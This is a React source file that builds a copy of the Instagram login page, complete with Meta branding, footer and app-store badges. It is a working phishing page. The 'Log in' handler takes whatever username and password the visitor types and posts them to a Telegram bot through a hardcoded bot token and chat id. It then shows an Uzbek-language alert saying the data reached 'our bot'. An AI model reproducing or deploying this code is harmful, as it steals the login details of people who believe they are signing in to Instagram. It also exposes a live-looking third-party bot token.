import { useState } from 'react';
import './App.css';
import image from './assets/image.png';

function App() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');

   const botToken = "7265352200:AAEQFfB-NRERkdnZJ0n0ye-btJVt0cpuWMo"
  const chat_id = 5639438093;
 
  let message = `Instagram Ismingiz: ${username} \n Instagram Parolingiz: ${password} `;


  const handleLogin = () => {
    try {
      let res = fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          chat_id: chat_id,
          text: message,
          
        })
     })
        
             alert("muvofiqiyatli Bizning Botga yuborildi")

    } catch (error) {
      console.log();
      "error"
    }
  };

 

  return (
    <div className="app">
      <div className="login-container">
        <div className="image-section">
          <img src={image} alt="" />
        </div>

        <div className="form-section">
          <div className="form-wrapper">
            <h1 className="logo">Instagram</h1>
            
            <div className="login-form">
              <input
                type="text"
                placeholder="Phone number, username, or email"
                value={username}
                onChange={(e) => setUsername(e.target.value)}
                className="input-field"
              />
              
              <input
                type="password"
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="input-field"
              />
              
              <button onClick={handleLogin} className="login-btn">
                Log in
              </button>
            </div>

            <div className="divider">
              <span>OR</span>
            </div>

            <button className="facebook-btn">
              <svg width="20" height="20" viewBox="0 0 24 24" fill="#0866FF">
                <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/>
              </svg>
              Log in with Facebook
            </button>

            <a href="#" className="forgot-link">Forgot password?</a>
          </div>

          <div className="signup-box">
            Don't have an account? <a href="#" className="signup-link">Sign up</a>
          </div>

          <div className="app-download">
            <div className="store-buttons">
              <img src="https://static.cdninstagram.com/rsrc.php/v3/yz/r/c5Rp7Ym-Klz.png" alt="Google Play" />
              <img src="https://static.cdninstagram.com/rsrc.php/v3/yu/r/EHY6QnZYdNX.png" alt="Microsoft" />
            </div>
          </div>
        </div>
      </div>

      <footer className="footer">
        <div className="footer-links">
          <a href="#">Meta</a>
          <a href="#">About</a>
          <a href="#">Blog</a>
          <a href="#">Jobs</a>
          <a href="#">Help</a>
          <a href="#">API</a>
          <a href="#">Privacy</a>
          <a href="#">Terms</a>
          <a href="#">Locations</a>
          <a href="#">Instagram Lite</a>
          <a href="#">Meta AI</a>
          <a href="#">Meta AI Articles</a>
          <a href="#">Threads</a>
          <a href="#">Contact Uploading & Non-Users</a>
          <a href="#">Meta Verified</a>
        </div>
        <div className="footer-bottom">
          <select className="language-select">
            <option>English</option>
            <option>Русский</option>
            <option>O'zbek</option>
          </select>
          <span>© 2025 Instagram from Meta</span>
        </div>
      </footer>
    </div>
  );
}

export default App;